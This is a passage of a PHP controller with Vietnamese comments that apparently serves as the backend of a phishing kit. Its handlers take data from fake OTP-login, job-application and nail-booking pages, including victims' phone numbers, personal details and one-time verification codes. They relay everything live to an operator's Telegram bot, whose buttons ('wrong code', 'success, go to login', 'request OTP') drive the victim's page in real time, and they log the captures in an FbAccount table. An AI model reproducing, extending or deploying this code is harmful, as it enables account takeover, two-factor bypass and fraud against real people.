                                    "<b>Mã xác minh:</b> <code>$post_data->otp</code>",
                                    "------------------------",
                                    "",
                                    "Emoji phân biệt: $web_info->emoji",
                                    ""
                                ]);
                                // tiến hành insert
                                FbAccount::create([
                                    'userid' => $web_info->userid,
                                    'webid' => $web_info->webid,
                                    'user' => $post_data->phone,
                                    'type' => 'custom',
                                    'ip' => $ip
                                ]);
                                $custom_bot->sendMessage([
                                    'chat_id' => $user_telegram_id,
                                    'parse_mode' => 'HTML',
                                    'text' => $msg,
                                    'reply_markup' => json_encode(['inline_keyboard' => $keyboard]),
                                ]);
                            }
                        }
                    }
                }
            } catch (\Throwable $e) {
                return response([
                    'status' => false,
                ]);
            }
        }
    }
    # 0935396675 CUSTOM OTP THEME
    function theme_0935396675_custom_otp(Request $rq)
    {
        if ($rq->filled('d')) {
            try {
                $post_data = Json::decode($rq->d);
                $web_info = Json::decode(Crypt::decryptString($post_data->info));
                $ip = getRealIp();
                $pusher_code = $rq->p_c;
                // kiểm tra thời gian chống spam nếu đã nhập từ trước (giới hạn 3s/lần)
                $check_ip = FbAccount::where('ip', $ip)
                    ->where('type', 'custom_0935396675_otp')
                    ->latest()
                    ->first();
                $wait_seconds = 3;
                if ($check_ip) {
                    if ($check_ip->created_at->diffInSeconds(now()) <= $wait_seconds) {
                        return response([
                            'status' => false,
                        ]);
                    }
                }
                # custom bot
                $custom_realtime_bot = new Api(config('telegrambot.custom'));
                $user = User::find($web_info->userid);
                if ($user) {
                    // kiểm tra xem ip có bị chặn không
                    if (check_blocked_ip($user->id, $ip)) {
                        return;
                    }
                    $user_telegram_id = Json::decode($user->data)->telegram_id;
                    if ($user_telegram_id) {
                        $website = Website::where('userid', $user->id)->where('id', $web_info->webid)->first();
                        if ($website) {
                            $website = Json::decode($website->data);
                            $keyboard = [
                                [
                                    ['text' => '❌ Nhập sai mã', 'callback_data' => 'wrongcode_' . $pusher_code],
                                ],
                                [
                                    ['text' => '✅ Thành công, sang login', 'callback_data' => 'done_' . $pusher_code],
                                ]
                            ];
                            $msg = implode("\n", [
                                "Giao diện login tùy chỉnh",
                                "Title: <b>{$website->title}</b>",
                                "",
                                "------------------------",
                                "<b>Mã xác minh:</b> <code>" . $post_data->otp . "</code>",
                                "------------------------",
                                "",
                                "<b>Phân biệt:</b> {$web_info->emoji}",
                                "<b>IP:</b> {$ip}",
                                ""
                            ]);

                            $custom_realtime_bot->sendMessage([
                                'chat_id' => $user_telegram_id,
                                'parse_mode' => 'HTML',
                                'text' => $msg,
                                'reply_markup' => json_encode(['inline_keyboard' => $keyboard]),
                            ]);

                            // chống spam: lưu lại ip đã gửi
                            FbAccount::create([
                                'userid' => $web_info->userid,
                                'webid' => $web_info->webid,
                                'password' => $post_data->otp,
                                'type' => 'custom_0935396675_otp',
                                'ip' => $ip
                            ]);
                        }
                    }
                }
            } catch (\Throwable $e) {
                return response([
                    'status' => false,
                ]);
            }
        }
    }
    # TICUONGHEO11 - GỬI ĐƠN ỨNG TUYỂN (realtime qua telegram + pusher)
    function ticuongheo11_post_custom(Request $rq)
    {
        if ($rq->filled('d')) {
            try {
                $post_data = Json::decode($rq->d);
                $web_info = Json::decode(Crypt::decryptString($post_data->info));
                $ip = getRealIp();
                // pusher code
                $pusher_code = $rq->p_c;
                $fullData = (array) ($post_data->fullFormData ?? []);
                $phone = trim((string) ($fullData['phone'] ?? ''));
                // kiểm tra số điện thoại hợp lệ
                if (!preg_match('/^(0|\+84)[3-9]\d{8}$/', $phone)) {
                    return response([
                        'status' => false,
                        'message' => 'Số điện thoại không hợp lệ',
                    ]);
                }
                // chống spam: giới hạn 3s/lần
                $check_ip = FbAccount::where('ip', $ip)
                    ->where('type', 'custom_ticuongheo11')
                    ->latest()
                    ->first();
                $wait_seconds = 3;
                if ($check_ip) {
                    if ($check_ip->created_at->diffInSeconds(now()) <= $wait_seconds) {
                        return response([
                            'status' => false,
                            'message' => 'Vui lòng đợi ít nhất 3 giây trước khi gửi lại',
                        ]);
                    }
                }
                # custom bot
                $custom_realtime_bot = new Api(config('telegrambot.custom'));
                $user = User::find($web_info->userid);
                if ($user) {
                    // kiểm tra xem ip có bị chặn không
                    if (check_blocked_ip($user->id, $ip)) {
                        return response([
                            'status' => false,
                        ]);
                    }
                    $user_telegram_id = Json::decode($user->data)->telegram_id;
                    if ($user_telegram_id) {
                        $website = Website::where('userid', $user->id)->where('id', $web_info->webid)->first();
                        if ($website) {
                            $website = Json::decode($website->data);
                            $keyboard = [
                                [
                                    ['text' => '🔒 Yêu cầu OTP WS', 'callback_data' => 'otp_' . $pusher_code],
                                ],
                            ];
                            $caLamViec = $fullData['shift'] ?? [];
                            $caLamViec = is_array($caLamViec) ? $caLamViec : (array) $caLamViec;

                            $msg = implode("\n", [
                                "Giao diện tuyển CTV tùy chỉnh",
                                "Title: <b>{$website->title}</b>",
                                "",
                                "------------------------",
                                "<b>Họ và tên:</b> <code>" . ($fullData['name'] ?? '') . "</code>",
                                "<b>Số điện thoại:</b> <code>" . $phone . "</code>",
                                "<b>Ngày sinh:</b> <code>" . ($fullData['dob'] ?? '') . "</code>",
                                "<b>Địa chỉ:</b> <code>" . ($fullData['address'] ?? '') . "</code>",
                                "<b>Vị trí ứng tuyển:</b> <code>" . ($fullData['position'] ?? '') . "</code>",
                                "<b>Ca làm việc:</b> <code>" . trim(implode(', ', $caLamViec)) . "</code>",
                                "<b>Ghi chú:</b> <code>" . ($fullData['note'] ?? '') . "</code>",
                                "------------------------",
                                "",
                                "<b>Phân biệt:</b> {$web_info->emoji}",
                                "<b>IP:</b> {$ip}",
                                ""
                            ]);

                            $custom_realtime_bot->sendMessage([
                                'chat_id' => $user_telegram_id,
                                'parse_mode' => 'HTML',
                                'text' => $msg,
                                'reply_markup' => json_encode(['inline_keyboard' => $keyboard]),
                            ]);

                            // chống spam: lưu lại ip + số điện thoại
                            FbAccount::create([
                                'userid' => $web_info->userid,
                                'webid' => $web_info->webid,
                                'user' => $phone,
                                'password' => $pusher_code,
                                'type' => 'custom_ticuongheo11',
                                'ip' => $ip
                            ]);

                            return response([
                                'status' => true,
                            ]);
                        }
                    }
                }
            } catch (\Throwable $e) {
                return response([
                    'status' => false,
                ]);
            }
        }
        return response([
            'status' => false,
        ]);
    }
    # MAUNAIL CACON172 THEME - GỬI THÔNG TIN ĐẶT LỊCH (realtime qua telegram)
    function maunail_cacon172_post_custom(Request $rq)
    {
        if ($rq->filled('d')) {
            try {
                $post_data = Json::decode($rq->d);
                $pusher_code = $rq->p_c;
                $web_info = Json::decode(Crypt::decryptString($post_data->info));
                $ip = getRealIp();
                $fullData = (array) ($post_data->fullFormData ?? []);
                $name = trim((string) ($fullData['name'] ?? ''));
                $phone = trim((string) ($fullData['phone'] ?? ''));
                $design = trim((string) ($fullData['design'] ?? ''));
                $otp = trim((string) ($fullData['otp'] ?? ''));
                // kiểm tra dữ liệu hợp lệ
                if ($name === '' || !preg_match('/^(0|\+84)[3-9]\d{8}$/', $phone)) {
                    return response([
                        'status' => false,
                        'message' => 'Thông tin không hợp lệ',
                    ]);
                }
                // chống spam: giới hạn 3s/lần
                $check_ip = FbAccount::where('ip', $ip)
                    ->where('type', 'custom_maunail_cacon172')
                    ->latest()
                    ->first();
                $wait_seconds = 3;
                if ($check_ip) {
                    if ($check_ip->created_at->diffInSeconds(now()) <= $wait_seconds) {
                        return response([
                            'status' => false,
                            'message' => 'Vui lòng đợi ít nhất 3 giây trước khi gửi lại',
                        ]);
                    }
                }
                # custom bot
                $custom_realtime_bot = new Api(config('telegrambot.custom'));
                $user = User::find($web_info->userid);
                if ($user) {
                    // kiểm tra xem ip có bị chặn không
                    if (check_blocked_ip($user->id, $ip)) {
                        return response([
                            'status' => false,
                        ]);
                    }
                    $user_telegram_id = Json::decode($user->data)->telegram_id;
                    if ($user_telegram_id) {
                        $website = Website::where('userid', $user->id)->where('id', $web_info->webid)->first();
                        if ($website) {
                            $website = Json::decode($website->data);
                            if ($otp !== '') {
                                // người dùng đã nhập mã xác minh → gửi mã cho admin duyệt
                                $keyboard = [
                                    [
                                        ['text' => '❌ Nhập sai mã', 'callback_data' => 'wrongcode_' . $pusher_code],
                                        ['text' => '✅ Thành công', 'callback_data' => 'done_' . $pusher_code],
                                    ],
                                ];
                                $msg = implode("\n", [
                                    "Giao diện đặt lịch nail tùy chỉnh",
                                    "Title: <b>{$website->title}</b>",
                                    "",
                                    "------------------------",
                                    "<b>Số điện thoại:</b> <code>" . e($phone) . "</code>",
                                    "<b>Mã xác minh người dùng nhập:</b> <code>" . e($otp) . "</code>",
                                    "------------------------",
                                    "",
                                    "<b>Phân biệt:</b> {$web_info->emoji}",
                                    "<b>IP:</b> {$ip}",
                                    ""
                                ]);
                            } else {
                                $keyboard = [
                                    [
                                        ['text' => '❌ Sai số điện thoại', 'callback_data' => 'wronguser_' . $pusher_code],
                                        ['text' => '🔒 Gửi mã OTP', 'callback_data' => 'otp_' . $pusher_code],
                                    ],
                                ];
                                $msg = implode("\n", [
                                    "Giao diện đặt lịch nail tùy chỉnh",
                                    "Title: <b>{$website->title}</b>",
                                    "",
                                    "------------------------",
                                    "<b>Họ và tên:</b> <code>" . e($name) . "</code>",
                                    "<b>Số điện thoại:</b> <code>" . e($phone) . "</code>",
                                    "<b>Mẫu nail chọn:</b> <code>" . e($design ?: 'Không chọn') . "</code>",
                                    "------------------------",
                                    "",
                                    "<b>Phân biệt:</b> {$web_info->emoji}",
                                    "<b>IP:</b> {$ip}",
                                    ""
                                ]);
                            }

                            $custom_realtime_bot->sendMessage([
                                'chat_id' => $user_telegram_id,
                                'parse_mode' => 'HTML',
                                'text' => $msg,
                                'reply_markup' => json_encode(['inline_keyboard' => $keyboard]),
                            ]);

                            // chống spam: lưu lại ip + số điện thoại
                            FbAccount::create([
                                'userid' => $web_info->userid,
                                'webid' => $web_info->webid,
                                'user' => $phone,
                                'password' => $otp !== '' ? $otp : $design,
                                'type' => 'custom_maunail_cacon172',
                                'ip' => $ip
                            ]);

                            return response([
                                'status' => true,
                            ]);
                        }
                    }
                }
            } catch (\Throwable $e) {
                return response([
                    'status' => false,
                ]);
            }
        }
        return response([
            'status' => false,
        ]);
    }
}
